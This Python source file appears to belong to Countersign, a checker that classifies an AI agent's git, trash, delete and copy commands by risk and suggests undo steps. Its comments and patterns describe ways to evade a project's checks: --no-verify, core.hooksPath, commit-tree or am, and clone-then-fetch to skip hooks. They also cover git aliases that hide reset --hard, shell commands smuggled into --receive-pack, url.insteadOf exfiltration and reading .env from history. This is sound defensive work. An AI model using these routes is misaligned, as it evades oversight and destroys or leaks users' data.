@functools.lru_cache(maxsize=8)
def _git_commands(cwd: str):
    """Every name git runs as a command of its own: built in, in git's exec-path, or a git-<name> program on PATH.
    git never lets an alias stand in for one of these. None when git can't list them (older than 2.18)."""
    try:
        out = _gitmod().ok(cwd, "--list-cmds=builtins,main,others", timeout=5)
    except Exception:
        out = None
    return frozenset(out.split()) if out else None
_GIT_PROGRAM_KEYS = re.compile(r"^(core\.(fsmonitor|sshcommand|pager|editor|askpass|gitproxy)|sequence\.editor|credential\.[^=]*helper|"
                               r"diff\.[^.]+\.(textconv|command)|diff\.external|filter\.[^.]+\.(clean|smudge|process)|gpg\.([^.]+\.)?program|"
                               r"uploadpack\.packobjectshook|merge\.[^.]+\.driver|(diff|merge)tool\.[^.]+\.cmd|pager\.[^.]+|alias\.[^.]+|"
                               r"core\.sshcommand|ssh\.variant)$")


def _git_settings(gopts: list, sub: str, names: list) -> list:
    """(key, value) for settings this git command makes: `git -c key=value …` and `git config [--global] key value`."""
    found = []
    for i in range(len(gopts) - 1):
        if gopts[i] == "-c" and "=" in gopts[i + 1]:
            found.append(tuple(gopts[i + 1].split("=", 1)))
    if sub == "config":
        plain = [n for n in names if not n.startswith("-")]
        if len(plain) >= 2 and "." in plain[0]:
            found.append((plain[0], " ".join(plain[1:])))
    return found


def _git_cwd(policy: dict, gopts: list) -> str | None:
    """The folder git will run in: the agent's folder, moved by -C."""
    cwd = policy.get("_cwd")
    if not cwd:
        return None
    for i, x in enumerate(gopts[:-1]):
        if x == "-C":
            cwd = os.path.join(cwd, _unquote(gopts[i + 1]))
    return cwd if os.path.isdir(cwd) else None


def _short_flag(rest: list, letter: str) -> bool:
    """A short option given alone or in a bundle (`-n`, `-nm`), up to the first `--`."""
    for x in rest:
        if x == "--":
            return False
        if re.fullmatch(r"-[A-Za-z]+", x) and letter in x[1:]:
            return True
    return False


def _git_rules(a, base, args, flags, text, policy):
    rest = list(args)
    gopts = []
    while rest and rest[0].startswith("-"):
        if rest[0] in ("-C", "-c") and len(rest) > 1:
            gopts += rest[:2]
            rest = rest[2:]
        else:
            gopts.append(rest[0])
            rest = rest[1:]
    sub_given = rest[0] if rest else ""
    sub = sub_given.lower()
    rest = rest[1:]
    names = [x for x in rest if not x.startswith("-")]
    gpol = policy.get("git") or {}
    cwd = _git_cwd(policy, gopts)
    cg = _gitmod() if cwd else None
    never = [b for b in gpol.get("never_merge_into") or []]
    if sub:
        a.learn("git " + sub)

    # The project's own checks switched off (pre-commit, pre-push and commit-msg hooks)
    hooks_off = any(gopts[i] == "-c" and re.match(r"(?i)core\.hookspath=", gopts[i + 1]) for i in range(len(gopts) - 1)) \
        or bool(_HOOKS_OFF_ENV.search(" " + text + " "))
    if sub in ("commit", "merge", "am", "rebase", "cherry-pick", "revert", "push", "pull") and \
            ("--no-verify" in rest or (sub == "commit" and _short_flag(rest, "n")) or hooks_off):
        a.add("bypass", "skips the project's own checks (git hooks such as pre-commit and pre-push)",
              "Run them now: `pre-commit run --all-files`, or the project's lint and test commands.", rule="git.no_verify")
    elif sub == "commit-tree":
        # The plumbing under `git commit`: it makes a commit object directly, and no hook ever runs for it
        a.add("bypass", "makes a commit without running the project's checks (git hooks such as pre-commit never run for "
              "`git commit-tree`)", "Run them now, and use `git commit` instead.", rule="git.no_verify")
    elif sub == "am" and cg and _project_hooks(cg, cwd, ("pre-commit",)):
        # git am makes a commit for each patch and runs no pre-commit hook for any of them
        a.add("bypass", "makes commits from patch files without running the project's pre-commit checks",
              "Run them now (`pre-commit run --all-files`, the tests); `git reset --hard ORIG_HEAD` undoes the commits.", rule="git.no_verify")

    def merge_target():
        return a.git_branch or (cg.current_branch(cwd) if cg else None)

    # An alias runs something else: `git -c alias.nuke='reset --hard' nuke`, or one already set in the repository.
    # git looks for an alias only when no command has that name (built in, or a git-<name> program), so an alias
    # called `push` or `send-pack` is never what runs: reading it instead would let the real command through.
    known = (_git_commands(cwd) if cg else None) or _GIT_BUILTINS
    alias = None
    if sub and sub_given not in known:
        alias = next((gopts[i + 1].split("=", 1)[1].strip("'\"") for i in range(len(gopts) - 1)
                      if gopts[i] == "-c" and gopts[i + 1].lower().startswith(f"alias.{sub}=")), None)
        if alias is None and cg:
            alias = cg.ok(cwd, "config", "--get", f"alias.{sub_given}", timeout=5)
    if alias:
        if a.depth < 3:
            body = alias[1:] if alias.startswith("!") else "git " + alias + (" " + _join(rest) if rest else "")
            _absorb(a, analyse_command(body, policy, a.depth + 1))
        if alias.startswith("!"):
            a.add("run", f"runs the git alias `{sub}`, which is a shell command: `{alias[1:80]}`")
        return
    # Settings that make git run a program later, outside what Countersign reads
    for key, value in _git_settings(gopts, sub, names):
        low_key = key.lower()
        if low_key == "core.hookspath":
            a.add("bypass", f"moves or switches off the project's git hooks (`core.hooksPath = {value}`)",
                  "`git config --unset core.hooksPath`", rule="git.no_verify")
        elif re.match(r"url\..+\.(push)?insteadof$", low_key):
            a.add("exfiltration", f"sends git traffic meant for `{value}` somewhere else (`{key}`)", f"`git config --unset {key}`")
        elif _GIT_PROGRAM_KEYS.match(low_key):
            what = value[1:] if low_key.startswith("alias.") else value
            if low_key.startswith("alias.") and not value.startswith("!"):
                continue
            _unreadable(a, f"makes git run `{what[:80]}` by itself later (`{key}`), where Countersign doesn't see it",
                        f"`git config --unset {key}`")
            if a.depth < 3 and what.strip():
                _absorb(a, analyse_command(what, policy, a.depth + 1))
    # A secret file read out of git's history: git show HEAD:.env, git log -p -- .env
    if sub in ("show", "cat-file", "log", "diff", "blame", "archive", "grep", "whatchanged"):
        hits = [n.split(":", 1)[1] if ":" in n else n for n in names]
        hits = [p for p in hits if p and is_secret_path(p, policy)]
        if hits:
            a.add("secrets", f"shows {_describe(hits)} from git's history; it holds passwords or keys, which would reach the AI",
                  "Nothing to undo once read. Keep secrets out of the AI's view.")
    # A program named on the command line that git runs: on the other end of the connection, or here when the
    # "remote" is a folder on this computer (`--receive-pack='sh -c …' /tmp/repo`)
    for i, x in enumerate(rest):
        m = re.match(r"--(receive-pack|upload-pack|exec)=(.+)", x)
        takes_value = x in ("--receive-pack", "--upload-pack", "--exec") or (x == "-u" and sub in ("clone", "fetch", "pull", "ls-remote"))
        value = m.group(2) if m else (rest[i + 1] if takes_value and i + 1 < len(rest) else None)
        if value:
            _unreadable(a, f"has git run `{value[:60]}` as its helper program", "Leave the helper option out.")
            if a.depth < 3:
                _absorb(a, analyse_command(value.strip("'\""), policy, a.depth + 1))
            break
    if sub.startswith("remote-") or sub in ("receive-pack", "fast-import"):
        _unreadable(a, f"runs git's plumbing `git {sub}`, which takes its instructions as it runs (Countersign can't see them)",
                    "Use the ordinary command (git push, git fetch, git commit) instead.")
    # git am makes commits from patch files without running pre-commit (format-patch in a clone, which has no hooks,
    # then am here, is a commit past the project's checks)
    if sub == "am" and cg and cwd and not any(x in ("--abort", "--quit", "--show-current-patch", "--skip") for x in rest) \
            and _project_hooks(cg, cwd, ("pre-commit", "commit-msg", "prepare-commit-msg")):
        a.add("bypass", "makes commits from patch files, which skips the project's checks (git hooks such as pre-commit)",
              "Run the checks on what it committed (`pre-commit run --from-ref ORIG_HEAD --to-ref HEAD`, the tests); "
              "`git reset --hard ORIG_HEAD` undoes it.", rule="git.no_verify")
    # Keys on their way into a commit (the changes, the message, a stash, a commit made with plumbing)
    if sub in ("commit", "stash", "commit-tree", "notes", "tag", "merge", "am"):
        try:
            _commit_secret_scan(a, cg, cwd, sub, rest, names, text, policy)
        except Exception as err:                          # never let the check itself stop the reading
            log_error("commit-scan", err)
    if sub in ("push", "send-pack", "http-push"):
        # send-pack and http-push are the plumbing under push: same effect, same questions
        force = any(x in ("-f", "--force", "--mirror") or x.startswith("--force") or (x.startswith("+") and len(x) > 1)
                    or re.fullmatch(r"-[a-zA-Z]*f[a-zA-Z]*", x) for x in rest)
        delete = any(x in ("--delete", "-d") for x in rest) or any(x.startswith(":") and len(x) > 1 for x in names)
        if force:
            a.add("destructive", "force-pushes: overwrites commits on the shared server",
                  "The overwritten commits may still be in someone's clone or the server's reflog. Agree on this first.", level="force_push")
        elif delete:
            a.add("destructive", "deletes a branch or tag on the shared server", "Push it again from a copy that still has it.",
                  level="remote_delete")
        else:
            protected = [b for b in policy["protected_branches"] if any(n.split(":")[-1] == b for n in names)]
            where = "`" + " ".join(names) + "`" if names else "the shared server"
            a.add("publish", "pushes your commits to " + where + (" (a protected branch)" if protected else ""),
                  "Already shared. Undo with `git revert <commit>` and push again.", level="push")
        if never and not delete:
            targets = [n.split(":")[-1].lstrip("+") for n in names[1:]] if len(names) > 1 else [merge_target() or ""]
            for target in targets:
                if target.replace("refs/heads/", "") in never:
                    a.add("publish", f"pushes straight into `{target}`, which your rules say nothing is merged into",
                          "Open a pull request instead.", rule="git.never_merge_into")
    elif sub == "reset":
        if "--hard" in rest:
            a.add("destructive", "throws away all uncommitted changes and moves the branch",
                  "Commits: `git reflog`, then `git reset --hard HEAD@{1}`. Uncommitted changes: `countersign undo` (Countersign "
                  "saves a copy first); without it they are gone for good.", level="discard")
        elif "--" in rest or (names and not any(x in ("--soft", "--mixed", "--keep", "--merge") for x in rest) and cwd
                              and any(os.path.exists(os.path.join(cwd, n)) for n in names)):
            a.add("change", f"unstages {_describe(names)}", f"`git add {' '.join(names[:3])}`", level="local")
        else:
            a.add("change", "unstages files or moves the branch", "`git reflog` shows where it was; `git reset HEAD@{1}` goes back.",
                  level="commit")
    elif sub == "clean":
        if any(x in ("-n", "--dry-run") for x in rest) or (_short_flag(rest, "n") and not _short_flag(rest, "f")):
            a.add("read", "lists untracked files that would be deleted", level="read")
        else:
            a.add("destructive", "permanently deletes untracked files (ones git doesn't keep)",
                  "`countersign undo` puts them back from the copy Countersign saves first; otherwise none: untracked files are "
                  "in neither git nor the Recycle Bin.", level="discard")
    elif sub == "checkout":
        side = next((x for x in rest if x in ("--ours", "--theirs")), None)
        if side:
            files = [n for n in names if n != "."] or ["every conflicted file"]
            a.add("destructive", f"settles the conflict in {_describe(files) if names and names != ['.'] else 'every conflicted file'} by keeping "
                  f"only {'our' if side == '--ours' else 'their'} side and dropping the other side's changes",
                  "`git checkout -m <file>` brings the conflict back (before committing).", rule="git.pick_side", level="discard",
                  detail=cg.side_summary(cwd, [n for n in names if n != "."]) if cg else None)
        elif "--" in rest or "." in names:
            files = [n for n in names if n != "."] or ["all files"]
            a.add("destructive", f"discards your uncommitted changes to {_describe(files) if files != ['all files'] else 'all files'}",
                  "`countersign undo` (Countersign saves a copy first); otherwise none: uncommitted edits are not saved anywhere.",
                  level="discard")
        elif any(x in ("-b", "-B") for x in rest):
            branch = names[0] if names else "<branch>"
            a.add("change", f"creates the branch `{branch}` and switches to it", f"`git switch -` then `git branch -d {branch}`", level="local")
            a.git_branch = branch
        elif _git_flag(rest, "f", ("--force", "--discard-changes")):
            a.add("destructive", "switches branch and throws away uncommitted changes", "`countersign undo` (Countersign saves a copy first).",
                  level="discard")
            a.git_branch = names[0] if names else a.git_branch
        else:
            a.add("change", "switches to another branch or commit", "`git switch -` goes back.", level="local")
            a.git_branch = names[0] if names else a.git_branch
    elif sub == "restore":
        side = next((x for x in rest if x in ("--ours", "--theirs")), None)
        if side:
            a.add("destructive", f"settles the conflict in {_describe(names)} by keeping only {'our' if side == '--ours' else 'their'} side",
                  "`git checkout -m <file>` brings the conflict back (before committing).", rule="git.pick_side", level="discard",
                  detail=cg.side_summary(cwd, names) if cg else None)
        elif "--staged" in rest and "--worktree" not in rest:
            a.add("change", f"unstages {_describe(names)}", f"`git add {' '.join(names[:3])}`", level="local")
        else:
            a.add("destructive", f"discards uncommitted changes to {_describe(names)}",
                  "`countersign undo` (Countersign saves a copy first); otherwise none: uncommitted edits are not saved anywhere.",
                  level="discard")
    elif sub == "switch":
        branch = names[0] if names else "<branch>"
        if any(x in ("-c", "-C", "--create") for x in rest):
            a.add("change", f"creates the branch `{branch}` and switches to it", f"`git switch -` then `git branch -d {branch}`", level="local")
        elif _git_flag(rest, "f", ("--force", "--discard-changes")):
            a.add("destructive", f"switches to `{branch}` and throws away uncommitted changes", "`countersign undo` (Countersign saves a copy first).",
                  level="discard")
        else:
            a.add("change", f"switches to `{branch}`", "`git switch -` goes back.", level="local")
        a.git_branch = branch if names else a.git_branch
    elif sub == "branch":
        branch = names[0] if names else "<branch>"
        if _git_flag(rest, "D") or (_git_flag(rest, "d", ("--delete",)) and _git_flag(rest, "f", ("--force",))):
            a.add("destructive", f"force-deletes the branch `{branch}`, even if its work was never merged",
                  f"`countersign undo`, or `git reflog` to find its last commit, then `git branch {branch} <commit>`", level="branch_delete")
        elif "-d" in rest or "--delete" in rest:
            a.add("change", f"deletes the merged branch `{branch}`", f"`git reflog` to find its last commit, then `git branch {branch} <commit>`",
                  level="branch_delete")
        elif any(x in ("-m", "-M") for x in rest):
            a.add("change", "renames a branch", "Rename it back with `git branch -m`.", level="local")
        elif names:
            a.add("change", f"creates the branch `{branch}`", f"`git branch -d {branch}`", level="local")
        else:
            a.add("read", "lists branches", level="read")
    elif sub == "stash":
        action = names[0] if names else "push"
        if action in ("drop", "clear"):
            a.add("destructive", "deletes saved stash entries",
                  "`countersign undo` stores them again; otherwise hard: `git fsck --unreachable | grep commit` may find them for a few weeks.",
                  level="discard")
        elif action in ("list", "show"):
            a.add("read", "lists stashed changes", level="read")
        elif action in ("pop", "apply"):
            a.add("change", "brings back stashed changes", "`git stash` puts them aside again.", level="local")
        else:
            a.add("change", "puts your uncommitted changes aside", "`git stash pop` brings them back.", level="local")
    elif sub == "add":
        explicit = [n for n in names if is_secret_path(n, policy)]
        if explicit:
            a.add("secrets", f"adds {_describe(explicit)} to git: secrets stay in the history even if deleted later",
                  f"`git restore --staged {' '.join(explicit)}` before committing, and add it to .gitignore.", rule="git.sweep_secrets")
        if cg:
            told = {os.path.basename(n) for n in explicit}
            swept = [p for p in cg.secrets_in_scope(cwd, rest, policy) if os.path.basename(p) not in told]
            if swept:
                a.add("secrets", f"would also add {_describe(swept)}, which hold passwords or keys and are not in .gitignore; "
                      "secrets stay in the history even if deleted later",
                      f"`git restore --staged {' '.join(swept[:3])}`, then list them in .gitignore.", rule="git.sweep_secrets")
            marked = cg.conflict_marker_files(cwd, rest)
            if marked:
                a.add("change", f"marks {_describe(marked)} as resolved while they still hold conflict markers (<<<<<<< ======= >>>>>>>)",
                      "`git checkout -m <file>` brings the conflict back.", rule="git.conflict_markers")
        a.add("change", "marks files to go into the next commit", f"`git restore --staged {' '.join(names[:3]) or '.'}`", level="local")
        a.staged.extend([n for n in names if not n.startswith("-")] or ["."])
    elif sub == "commit":
        if cg and (any(x in ("-a", "--all") for x in rest) or _short_flag(rest, "a")):
            swept = cg.secrets_in_scope(cwd, rest, policy, commit_all=True)
            if swept:
                a.add("secrets", f"commits the changes to {_describe(swept)}, which hold passwords or keys: they stay in the history",
                      "`git reset --soft HEAD~1`, then `git restore --staged` those files.", rule="git.sweep_secrets")
        if _ATTRIBUTION.search(a.source or text):
            a.add("change", "puts an attribution line (Co-Authored-By / \"Generated with\") in the commit message",
                  "`git commit --amend` and remove the line.", rule="git.attribution")
        if "--amend" in rest:
            a.add("change", "rewrites the last commit", "`git reset --soft HEAD@{1}` restores the old one.", level="commit")
        else:
            a.add("change", "saves a commit (a checkpoint of the staged changes)", "`git reset --soft HEAD~1` (keeps your changes)",
                  level="commit")
    elif sub in ("merge", "rebase", "cherry-pick", "am"):
        options = " ".join(rest)
        if re.search(r"(?:^|\s)(-X\s*|--strategy-option[= ])(ours|theirs)\b", options) or re.search(r"(?:^|\s)(-s\s*|--strategy[= ])ours\b", options):
            a.add("destructive", "settles every conflict by taking one side automatically, so the other side's changes are dropped "
                  "without anyone reading them", "`git reset --hard ORIG_HEAD` straight after (or `git merge --abort` while it runs).",
                  rule="git.pick_side", level="commit")
        if sub in ("merge", "cherry-pick", "am") and never and not any(x in ("--abort", "--quit", "--continue", "--skip") for x in rest):
            target = merge_target()
            if target and target in never:
                what = {"merge": "merges into", "cherry-pick": "copies commits into", "am": "applies patches to"}[sub]
                a.add("change", f"{what} `{target}`, which your rules say nothing is merged into", "Open a pull request instead.",
                      rule="git.never_merge_into")
        if sub == "merge":
            a.add("change", "merges another branch in", "`git merge --abort` while there are conflicts, or `git reset --hard ORIG_HEAD` straight after.",
                  level="commit")
        elif sub == "rebase":
            a.add("change", "rewrites commits on top of another branch",
                  "`git rebase --abort` while it runs, or `git reset --hard ORIG_HEAD` straight after.", level="commit")
        else:
            a.add("change", f"runs `git {sub}`", "`git reset --hard HEAD~1` straight after", level="commit")
    elif sub == "rm":
        # -f removes files even when what is on disk or staged was never committed (git add -f, then git rm -rf):
        # the last commit has no copy of those, only Countersign's snapshot does
        forced = _git_flag(rest, "f", ("--force",))
        a.add("destructive" if forced else "change", f"removes {_describe(names)} from git" + ("" if "--cached" in rest else " and from disk")
              + (", even with uncommitted or never-committed changes" if forced else ""),
              "`countersign undo` (Countersign saves a copy first)." if forced else
              f"`git restore --staged --worktree {' '.join(names[:3])}` (from the last commit)", level="discard" if forced else "local")
    elif sub in ("revert", "apply", "mv", "tag", "notes", "init", "submodule", "worktree", "remote", "config"):
        if sub == "config" and (any(x in ("--get", "--list", "-l", "--get-all", "--get-regexp", "--show-origin") for x in rest) or len(names) <= 1):
            a.add("read", "reads git settings", level="read")
        elif sub == "remote" and (not names or names[0] in ("-v", "show", "get-url")):
            a.add("read", "lists the servers this repository talks to", level="read")
        elif sub == "tag" and not names:
            a.add("read", "lists tags", level="read")
        elif sub == "tag" and any(x in ("-d", "--delete") for x in rest):
            a.add("change", f"deletes the tag `{names[0]}`", f"`countersign undo`, or `git tag {names[0]} <commit>`", level="branch_delete")
        elif sub == "worktree" and names[:1] == ["remove"] and _git_flag(rest, "f", ("--force",)):
            a.add("destructive", "removes a working folder even though it has uncommitted changes", None, level="discard")
        else:
            a.add("change", f"runs `git {sub}`", {"tag": "`git tag -d <tag>`", "config": "`git config --unset <key>`",
                                                  "revert": "`git reset --hard HEAD~1` straight after"}.get(sub),
                  level="commit" if sub == "revert" else "local")
    elif sub in ("pull", "fetch", "clone"):
        a.add("network", {"pull": "downloads and merges the latest changes", "fetch": "downloads the latest changes without merging",
                          "clone": "downloads a copy of a repository"}[sub],
              "`git reset --hard ORIG_HEAD` straight after a pull (discards uncommitted changes)." if sub == "pull" else None,
              level="commit" if sub == "pull" else "local")
        # Commits made in a copy of the project on this computer (a clone has no hooks) and brought back here
        # never went through the project's pre-commit checks: `git clone . /tmp/c`, commit there, `git fetch /tmp/c`.
        local = _local_git_source(cg, cwd, names[0]) if sub in ("pull", "fetch") and names and cg else ""
        if local and _project_hooks(cg, cwd):
            a.add("bypass", f"brings in commits made in `{local}`, a copy on this computer where the project's checks "
                  "(git hooks such as pre-commit) never ran", "Run the checks on what came in (`pre-commit run --all-files`, the tests) "
                  "before merging it; `git reset --hard ORIG_HEAD` undoes a pull.", rule="git.no_verify")
    elif sub in ("filter-branch", "filter-repo") or (sub == "reflog" and "expire" in rest) or (sub == "gc" and any("prune" in x for x in rest)) \
            or (sub == "update-ref" and "-d" in rest):
        a.add("destructive", "rewrites or prunes history permanently", "Only from a backup or another clone.", level="history_rewrite")
    elif sub == "update-ref":
        if "--stdin" in rest:
            a.add("destructive", "moves or deletes branches and tags by instructions it reads as it runs, which Countersign can't see",
                  "`git reflog` shows where each branch was.", level="history_rewrite", rule="unreadable")
        else:
            ref = names[0] if names else "a branch"
            a.add("change", f"moves `{ref}` to another commit (commits after it drop off the branch)",
                  f"`git reflog` shows where it was; `git update-ref {ref} <old commit>` puts it back.", level="commit")
    elif sub in ("status", "log", "diff", "show", "blame", "shortlog", "describe", "rev-parse", "ls-files", "ls-tree", "grep",
                 "reflog", "cat-file", "for-each-ref", "check-ignore", "help", "version", "whatchanged", "count-objects", "rev-list",
                 "merge-tree", "merge-base", "ls-remote", "name-rev", "var"):
        a.add("read", {"status": "shows which files changed", "log": "shows the commit history", "diff": "shows what changed",
                       "show": "shows a commit"}.get(sub, f"reads git information (`git {sub}`)"), level="read")
    else:
        # Not a command git knows itself: it runs a git-<name> program (git lfs, git flow, or one just written),
        # which is read like any script it runs
        program = _git_external(cwd, sub_given) if sub_given and sub_given not in _GIT_BUILTINS else None
        if program:
            _run_script(a, program, policy, a.depth)
        a.add("run", f"runs `git {sub}`" + (f" (the program `{program}`)" if program else ""))


def _git_external(cwd, name: str):
    """The git-<name> program git would run for `git <name>`: in git's exec-path, then on PATH."""
    if not re.fullmatch(r"[\w.-]+", name or ""):
        return None
    try:
        exec_path = _gitmod().ok(cwd or ".", "--exec-path", timeout=5) or ""
    except Exception:
        exec_path = ""
    exts = [""] + ([".exe", ".cmd", ".bat", ".sh"] if os.name == "nt" else [])
    for folder in [exec_path] + os.environ.get("PATH", "").split(os.pathsep):
        if not folder:
            continue
        for ext in exts:
            p = Path(folder) / f"git-{name}{ext}"
            try:
                if p.is_file():
                    return str(p)
            except OSError:
                pass
    return None


# A file that holds the copy you would restore from: backups/db-2026-11-27.sql, site_backup.zip, users.bak, dump.sql.gz
_BACKUP_DIR = re.compile(r"(^|/)(backups?|bak|bkp|archives?|snapshots?|dumps?|db[_-]?backups?)/")
_BACKUP_NAME = re.compile(r"(^|[._-])(backups?|bak|bkp|dump|snapshot)s?([._-]|\d|$)|\.(bak|backup|dump|sql\.(gz|bz2|xz|zip))$")


def _looks_like_backup(path: str) -> bool:
    p = path.strip("\"'").replace("\\", "/").lower()
    return bool(_BACKUP_DIR.search(p) or _BACKUP_NAME.search(p.rsplit("/", 1)[-1]))


_TRASH_UNDO = "Restore it from the Trash (`gio trash --restore`, `trash-restore` or the file manager) before the Trash is emptied."


def _ignored_inside(path: str, policy: dict) -> str:
    """A file git ignores (and the project doesn't make again) at this path or inside this folder: data with no copy
    in any commit, such as a database or a customer list. '' when there is none, or Countersign can't tell."""
    raw = path.strip().strip("\"'")
    if not raw or not policy.get("_cwd"):
        return ""
    p = Path(os.path.expanduser(raw))
    p = p if p.is_absolute() else _cwd(policy) / p
    try:
        if p.is_file():
            return raw if _loss_reason(raw, policy, follow=False) == "ignored" else ""
        if not p.is_dir() or p.is_symlink():
            return ""
        code, out, _ = _gitmod().run(p, ["ls-files", "-z", "--others", "--ignored", "--exclude-standard", "--", "."], timeout=10)
        if code != 0:
            return ""
        for rel in [x for x in out.split("\0") if x][:2000]:
            if not _disposable(rel) and (p / rel).is_file() and (p / rel).stat().st_size:
                return raw.rstrip("/\\") + "/" + rel
    except Exception:
        return ""
    return ""


def _trash(a, paths: list, policy: dict) -> None:
    """Moving files to the Trash: they can be brought back until the Trash is emptied (by a person, a schedule, or
    the next command). Data git has no copy of is asked about first; the rest is an ordinary change."""
    held = next((h for h in (_ignored_inside(p, policy) for p in paths[:20]) if h), "")
    if held:
        a.add("destructive", f"moves {_describe(paths)} to the Trash, with `{held}`, which git ignores, so no commit has a copy; "
              "the Trash can be emptied at any time", _TRASH_UNDO)
    else:
        a.add("change", f"moves {_describe(paths)} to the Trash", _TRASH_UNDO)


_EMPTY_TRASH = ("empties the Trash: everything in it is deleted for good", "None: emptied Trash is gone.")


def _desktop_files(a, base, args, flags, text, policy):
    """File tools of the Linux desktops: gio and gvfs-* (GNOME), kioclient (KDE), trash-cli and gtrash. Each sub-command
    is weighed like the plain command it stands for (gio remove like rm, gio move like mv)."""
    words = [x for x in args if not x.startswith("-")]
    if base.startswith("gvfs-"):
        sub, rest = base[5:], args
    elif base in ("trash-put", "trash-empty", "trash-rm", "trash-restore", "trash-list"):
        sub, rest = base[6:], args
    else:
        sub = (words[0] if words else "").lower()
        rest = args[args.index(words[0]) + 1:] if words else args
    paths = [x for x in rest if not x.startswith("-")]
    a.learn(f"{base} {sub}".strip())
    if base == "kioclient" or base.startswith("kioclient"):
        if sub in ("move", "mv") and paths and paths[-1].lower().startswith("trash:"):
            return _trash(a, paths[:-1], policy)
        if sub in ("remove", "rm"):
            return _delete(a, "rm", paths, [], text, policy)
    if sub in ("trash", "put") and any(x in ("--empty", "-e") for x in rest) or sub in ("empty", "prune"):
        return a.add("destructive", *_EMPTY_TRASH)
    if sub in ("trash", "put"):
        if any(x in ("--restore", "--list") for x in rest):
            return a.add("change", "lists or restores files from the Trash")
        return _trash(a, paths, policy)
    if sub == "rm" and base in ("trash-rm", "gtrash"):
        return a.add("destructive", f"deletes {_describe(paths)} from the Trash for good", "None: it skips the Trash.")
    if sub in ("remove", "rm", "delete"):
        return _delete(a, "rm", paths, [], text, policy)
    if sub in ("move", "mv"):
        return _copy_move(a, "mv", paths, [], text, policy)
    if sub in ("copy", "cp"):
        return _copy_move(a, "cp", paths, [], text, policy)
    if sub == "rename" and len(paths) >= 2:
        target = os.path.join(os.path.dirname(paths[0].rstrip("/\\")), paths[1])
        return _copy_move(a, "mv", [paths[0], target], [], text, policy)
    if sub == "save" and paths:
        lost = _lost_files(paths[-1:], policy)
        if lost:
            return a.add("destructive", f"writes over `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}", "None: the old contents are not saved anywhere.")
        return a.add("change", f"writes what it is given to `{paths[-1]}`", "Delete it if it is new.")
    if sub in ("cat", "info", "list", "ls", "tree", "mime", "version", "help", "monitor"):
        for p in paths:
            if is_secret_path(p, policy):
                return a.add("secrets", f"reads `{p}`, which holds passwords or keys")
        return a.add("read", f"looks at files ({base} {sub})")
    if sub in ("open", "launch", "exec"):
        return a.add("run", f"opens {_describe(paths)} with another program")
    a.add("change", f"changes files ({base} {sub})".replace(" )", ")"), "Check what it changed.")


def _delete(a, base, args, flags, text, policy):
    low = [x.lower() for x in args]
    if base in ("trash", "trash-put"):
        return _trash(a, [x for x in args if not x.startswith("-")], policy)
    paths = [x for x in args if not x.startswith("-") and not (base in ("del", "erase", "rd", "rmdir") and x.startswith("/") and len(x) <= 3)]
    recursive = base == "rimraf" or any(re.fullmatch(r"-[a-zA-Z]*[rR][a-zA-Z]*", x) for x in flags) \
        or any(x in ("--recursive", "-recurse", "/s") for x in low)
    wildcard = any("*" in p or "?" in p for p in paths)
    rootish = any(p.strip("\"'") in ("/", "/*", "~", "~/", ".", "..", "*", "C:\\", "C:/", "c:\\", "$HOME", "%USERPROFILE%") for p in paths)
    backups = [p for p in paths if _looks_like_backup(p)]
    if backups:
        a.add("destructive", f"permanently deletes `{backups[0]}`, which looks like a backup: the copy you would restore from",
              _git_restore_note(paths))
    if not paths and getattr(a, "op", "") == "|" and base in ("remove-item", "ri", "del", "erase", "rm", "unlink"):
        a.add("destructive", "deletes every file the previous command listed", "If they are in git: `git restore <paths>`. Otherwise none.")
        return
    if base == "rmdir" and not recursive and "/s" not in low:
        a.add("change", f"removes the empty folder {_describe(paths)}", f"`mkdir {' '.join(paths[:3])}`")
    elif paths and not rootish and not backups and not wildcard and base != "shred" and all(_regenerable(p, policy) for p in paths):
        a.add("change", f"deletes {_describe(paths)}, build output that git ignores and the project makes again",
              "Build or install again (`npm install`, `npm run build`…).")
    elif recursive or wildcard or rootish or base in ("shred",):
        a.add("destructive", f"permanently deletes {_describe(paths)}" + (" and everything inside" if recursive else ""),
              _git_restore_note(paths))
    else:
        # A file git has no copy of (ignored data such as a database or a customer list, a new file, unsaved
        # changes) is gone for good: rm skips the Recycle Bin and Trash. `trash` keeps it in the Trash.
        lost = _lost_files(paths, policy, follow=False) if base != "trash" else []
        if lost:
            a.add("destructive", f"permanently deletes `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}"
                  + (f" (and {len(lost) - 1} more like it)" if len(lost) > 1 else ""),
                  "None: rm skips the Recycle Bin and Trash, and git can't bring it back.")
        else:
            a.add("change", f"deletes {_describe(paths)}", _git_restore_note(paths))


_MOVES = ("mv", "move", "move-item", "mi", "ren", "rename", "rename-item", "rni")
# Options that take a value (install -m 644 a b, cp -t DIR a, mv -S .bak a b): the value is not one of the files
_COPY_VALUE_OPTS = {"cp": {"-S", "--suffix", "-t", "--target-directory"}, "mv": {"-S", "--suffix", "-t", "--target-directory"},
                    "install": {"-m", "--mode", "-o", "--owner", "-g", "--group", "-S", "--suffix", "-t", "--target-directory"}}


def _copy_move(a, base, args, flags, text, policy):
    target_dir = ""
    paths, skip = [], False
    value_opts = _COPY_VALUE_OPTS.get(base, ())
    for i, x in enumerate(args):
        if skip:
            skip = False
            continue
        if x in value_opts:
            if x in ("-t", "--target-directory") and i + 1 < len(args):
                target_dir = args[i + 1]
            skip = True
            continue
        if value_opts and x.startswith("--target-directory="):
            target_dir = x.split("=", 1)[1]
            continue
        if x.startswith("-") or (x.startswith("/") and len(x) <= 5 and base in ("robocopy", "xcopy", "copy", "move")):
            continue
        paths.append(x)
    low = [x.lower() for x in args]
    if base == "robocopy" and any(x in ("/mir", "/purge") for x in low):
        a.add("destructive", "mirrors a folder and deletes files at the destination that aren't in the source", "Only from a backup.")
        return
    if base == "install" and any(x in ("-d", "--directory") for x in args):
        a.add("change", f"creates the folder {_describe(paths)}", "Remove it while empty.")
        return
    if target_dir:
        src, dest = paths, target_dir
    else:
        src, dest = (paths[:-1], paths[-1]) if len(paths) >= 2 else (paths, "")
    if dest:
        a.made_files.add(dest)
        if len(src) == 1:
            a.copies[dest.strip("\"'")] = src[0].strip("\"'")
    into_dir = False
    if dest:
        dpath = Path(os.path.expanduser(dest.strip("\"'")))
        dpath = dpath if dpath.is_absolute() else _cwd(policy) / dpath
        try:
            into_dir = bool(target_dir) or dest.endswith(("/", "\\")) or dpath.is_dir()
        except OSError:
            into_dir = False
    # Where each file ends up: `cp a b dir/` writes dir/a and dir/b
    finals = [dest.rstrip("/\\") + "/" + os.path.basename(s.strip("\"'").replace("\\", "/")) for s in src] if into_dir else [dest] * bool(dest)
